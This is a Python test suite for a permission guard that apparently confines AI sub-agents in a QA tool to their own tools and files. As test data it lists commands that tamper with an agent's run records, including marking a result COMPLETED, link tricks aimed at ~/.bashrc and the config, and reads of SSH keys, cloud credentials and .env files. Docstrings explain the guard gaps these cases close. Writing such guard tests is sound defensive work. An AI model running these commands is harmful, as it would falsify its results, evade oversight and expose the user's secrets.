            self.assertIsNone(bash(cmd, RUN), cmd)  # the main session: the user's own commands

    def test_no_command_of_the_explorers_changes_its_run_file_or_brief(self):
        """Found in review: only a redirect, a Write and --filename into the run file were denied; cp, mv, tee, dd,
        sed -i, rm, truncate and touch fell to the permission prompt. Touching the brief makes the run file look like an
        earlier attempt's, and the next `qa-mem case` starts it over."""
        from guard_support import marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        (out / "scratch").mkdir()
        for f in ("run-form.json", "brief-form.md", "run-zones.json", "brief-zones.md"):
            (out / ".data" / f).write_text("{}")
        marker(cwd, run_dir=str(out), slug="form")
        for cmd in (
            f"cp /tmp/x.json {out}/.data/run-form.json",
            f"cp {out}/scratch/run-form.json {out}/.data/",
            f"mv {out}/.data/run-form.json {out}/scratch/r.json",
            f"mv {out}/scratch/r.json {out}/.data/run-zones.json",  # another page's
            f"echo '{{}}' | tee {out}/.data/run-form.json",
            f"echo '{{}}' | dd of={out}/.data/run-form.json",
            f"sed -i s/INCOMPLETE/COMPLETED/ {out}/.data/run-form.json",
            f"rm {out}/.data/run-form.json",
            f"rm -f {out}/.data/run-*.json",
            f"truncate -s 0 {out}/.data/run-form.json",
            f"touch {out}/.data/brief-form.md",
            "touch qa-out/r/.data/brief-zones.md",
            f"cp /tmp/b.md {out}/.data/brief-form.md",
            f"rm {out}/.data/brief-form.md",
        ):
            self.assertIn("qa-mem case, record and finish", bash(cmd, cwd, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, cwd), cmd)  # the main session: the user's own commands
        for cmd in (
            f"cat {out}/.data/run-form.json",
            f"grep -c TC- {out}/.data/brief-form.md",
            f"cp {out}/.data/run-form.json {out}/scratch/r.json",
            f"touch {out}/scratch/x.yml",
        ):
            self.assertIsNone(bash(cmd, cwd, explorer=True), cmd)

    def test_case_record_and_finish_write_only_the_markers_run_and_slug(self):
        from guard_support import decision, marker

        cwd = project()
        out = cwd / "qa-out/r"
        (out / ".data").mkdir(parents=True)
        marker(cwd, run_dir=str(out), slug="form")
        for cmd in (
            f"qa-mem case '{out}' --slug form TC-1 PASS --note 'Saved 130'",
            f"qa-mem case {out} --slug=form TC-2 FAIL --bug BUG-1 --note '--slug other'",  # an option's value
            f'qa-mem record \'{out}\' --slug form \'{{"summary": "s", "notes": "--slug x"}}\'',
            f"qa-mem finish '{out}' --slug form",
            f"qa-mem finish '{out}' --slug form --close",
            "qa-mem finish qa-out/r --slug form",  # relative to the cwd: the same folder
        ):
            self.assertEqual(decision(cmd, cwd, agent_type=EX), "allow", cmd)
        for cmd in (
            f"qa-mem case '{cwd}/qa-out/other' --slug form TC-1 PASS --note x",  # another run folder
            "qa-mem finish --slug form",
            "qa-mem finish $OUT --slug form",
        ):
            self.assertIn("--slug form", bash(cmd, cwd, explorer=True) or "", cmd)
            self.assertIsNone(bash(cmd, cwd), cmd)  # the main session may (the user's own commands)
        # found in review: the slug differs from the marker's when an explorer of another page was resumed after this
        # one was dispatched (cli._own_run); the denial must not steer its results into this page's file
        for cmd in (
            f"qa-mem case '{out}' --slug other TC-1 PASS --note x",  # another page of this run
            f"qa-mem record '{out}' --slug form --slug other '{{}}'",
            f"qa-mem finish '{out}'",
        ):
            said = bash(cmd, cwd, explorer=True) or ""
            self.assertIn("`slug:` line of your brief", said, cmd)
            self.assertNotIn("--slug form", said, cmd)
            self.assertIsNone(bash(cmd, cwd), cmd)
        marker(cwd)  # a marker without a run: no run file to write
        self.assertIsNotNone(bash(f"qa-mem finish '{out}' --slug form", cwd, explorer=True))

    def test_explorer_has_only_its_tools(self):  # it inherited every MCP server of the session (GitHub, Slack, ...)
        for name in (
            "mcp__github__create_issue",
            "mcp__slack__post_message",
            "Edit",
            "WebFetch",
            "Agent",
            "NotebookEdit",
        ):
            self.assertIn("not one of its tools", tool(name, EX, cwd=RUN) or "", name)
            self.assertIsNone(
                tool(name, "", cwd=RUN) if name.startswith("mcp__") else None
            )  # the main session keeps them
        for name in ("Read", "Grep", "Glob", "ToolSearch"):
            self.assertIsNone(tool(name, EX, cwd=RUN, file_path=str(RUN / "qa-out/r/.data/run-form.json")), name)

    def test_a_hard_link_to_the_marker_or_the_config_is_no_run_file(self):  # found in audit
        """`ln qa-out/.active qa-out/r/evidence/m.json` makes a second name for the marker's bytes: a write to it
        rewrites the marker (faults, API writes) or the config (allowedHosts), whatever the path says."""
        cwd = project(expires=0)
        ev = cwd / "qa-out/r/evidence"
        ev.mkdir(parents=True)
        os.link(cwd / "qa-out/.active", ev / "m.json")
        os.link(CFG, ev / "c.json")
        (ev / "n.json").write_text("{}")  # the control: a file of its own
        try:
            for f in ("m.json", "c.json"):
                for cmd in (f"echo x > qa-out/r/evidence/{f}", f"cp /tmp/x.json qa-out/r/evidence/{f}"):
                    self.assertIsNotNone(bash(cmd, cwd, True), cmd)
                self.assertIsNotNone(tool("Write", EX, cwd=cwd, file_path=str(ev / f), content="{}"), f)
            self.assertIsNone(bash("echo x > qa-out/r/evidence/n.json", cwd, True))
            self.assertIsNone(tool("Write", EX, cwd=cwd, file_path=str(ev / "n.json"), content="{}"))
        finally:
            os.unlink(ev / "c.json")

    def test_the_explorer_makes_no_link(self):  # found in audit
        """A link made earlier in the same call is not there when the guard resolves the later paths: the redirect
        to `evidence/b.txt` writes ~/.bashrc, the `rm` removes the marker."""
        for cmd in (
            "ln -s ~/.bashrc qa-out/r/evidence/b.txt; echo x >> qa-out/r/evidence/b.txt",
            "ln -s ../../.active qa-out/r/evidence/m.json && echo '{}' > qa-out/r/evidence/m.json",
            "ln -s qa-out q; rm q/.active",
            "ln qa-out/.active qa-out/r/evidence/m.json",
            "link qa-out/.active qa-out/r/evidence/m.json",
            "cp -s ~/.bashrc qa-out/r/evidence/b.txt",
            "cp -al qa-out qa-out/r/scratch/q",
            "cp --symbolic-link ~/.bashrc qa-out/r/evidence/b.txt",
            "/usr/bin/ln -sf ~/.bashrc qa-out/r/evidence/b.txt",
        ):
            self.assertIn("link", bash(cmd, RUN, True) or "", cmd)
        self.assertIsNone(bash("ln -s ~/.bashrc /tmp/b", RUN))  # the main session's own
        self.assertIsNone(bash("ln -s /tmp/a /tmp/b", RUN, True))  # nowhere near a run folder
        self.assertIsNone(bash("cp -r qa-out/r/evidence qa-out/r/scratch/e", RUN, True))


class R7Mapper(Case):
    def test_mapper_reads_source_and_writes_only_its_map(self):
        cwd = project()
        (cwd / "src").mkdir()
        (cwd / "src/routes.js").write_text("export default []\n")
        (cwd / ".env").write_text("DB_PASSWORD=hunter2\n")
        (cwd / "src/server.key").write_text("x")
        m = lambda name, **tin: tool(name, MAPPER, cwd, **tin)
        for name, tin in [
            ("Read", {"file_path": "src/routes.js"}),
            ("Grep", {"pattern": "path", "path": str(cwd), "output_mode": "content"}),
            ("Glob", {"pattern": "src/**/*.js"}),
            ("LS", {"path": str(cwd)}),
            ("Grep", {"pattern": "x", "glob": "*.{js,ts}"}),
        ]:
            self.assertIsNone(m(name, **tin), (name, tin))
        for name in (
            "Bash",
            "Edit",
            "WebFetch",
            "Agent",
            "NotebookEdit",
            "MultiEdit",
            "mcp__playwright__browser_navigate",
            "mcp__filesystem__read_file",
        ):
            self.assertIsNotNone(m(name, command="ls", path=str(cwd)), name)
        for f in [
            ".env",
            "src/.env.production",
            "src/server.key",
            "~/.ssh/id_ed25519",
            "~/.aws/credentials",
            "~/.kube/config",
            "~/.config/gcloud/application_default_credentials.json",
            "~/.netrc",
            str(DB),
            str(CFG),
            str(CK),
        ]:
            self.assertIsNotNone(m("Read", file_path=f), f)
        self.assertIsNotNone(m("Grep", pattern="x", path="~/.ssh", output_mode="content"))
        self.assertIsNotNone(m("Glob", pattern="**/*", path="~/.aws"))
        self.assertIsNotNone(m("LS", path=str(D)))
        ok = cwd / "qa-out/init/code-map-frontend.json"
        self.assertIsNone(m("Write", file_path=str(ok), content="{}"))
        self.assertIsNone(m("Write", file_path=f"{cwd}/qa-out/init/code-map-backend-2.json", content="{}"))
        with mock.patch.dict(os.environ, CLAUDE_PROJECT_DIR=str(cwd)):
            self.assertIsNone(tool("Write", MAPPER, TMP, file_path=str(ok), content="{}"))
        for bad in (
            "qa-out/init/scan-frontend.json",
            "qa-out/init/code-map-evil.json",
            "qa-out/.active",
            "src/routes.js",
            str(CFG),
            "qa-out/init/../init2/code-map-tests.json",
        ):
            self.assertIsNotNone(m("Write", file_path=bad, content="{}"), bad)
        (cwd / "qa-out/init").mkdir(parents=True)
        os.symlink(cwd / "src/routes.js", cwd / "qa-out/init/code-map-tests.json")
        self.assertIsNotNone(m("Write", file_path=f"{cwd}/qa-out/init/code-map-tests.json", content="{}"))  # a link out
        for at in ("QA-MAPPER ", " qa-mapper", "qa-sdet:QA-Mapper"):
            self.assertIsNotNone(tool("Bash", at, cwd, command="ls"), at)

    def test_a_brace_filter_naming_a_secret_file_is_refused(self):
        # ripgrep's -g matches a {a,b} list and searches the file even when .gitignore or a dot hides it
        m = lambda name, **tin: tool(name, MAPPER, project(), **tin)
        for name, tin in [
            ("Grep", {"pattern": "x", "glob": "*.{pem,key}"}),
            ("Grep", {"pattern": "x", "glob": "**/{.env,.env.local}"}),
            ("Grep", {"pattern": "x", "glob": "{src,lib}/.env"}),
            ("Grep", {"pattern": "x", "glob": "**/*.{ts,{pem,js}}"}),
            ("Glob", {"pattern": "**/.{env,npmrc}"}),
            ("Grep", {"pattern": "x", "glob": "{" + ",".join(f"a{i}" for i in range(70)) + ",.env}"}),  # too many
        ]:
            self.assertIsNotNone(m(name, **tin), (name, tin))
        for name, tin in [
            ("Grep", {"pattern": "x", "glob": "**/*.{ts,tsx}"}),
            ("Grep", {"pattern": "x", "glob": "{src,lib}/**/*.{js,jsx}"}),
            ("Glob", {"pattern": "src/**/*.{vue,svelte}"}),
        ]:
            self.assertIsNone(m(name, **tin), (name, tin))

    def test_secret_names_match_codemap_scan(self):
        self.assertEqual(gp.SECRET_FILE_RE.pattern, scan.SECRET_FILE_RE.pattern)


if __name__ == "__main__":
    unittest.main()
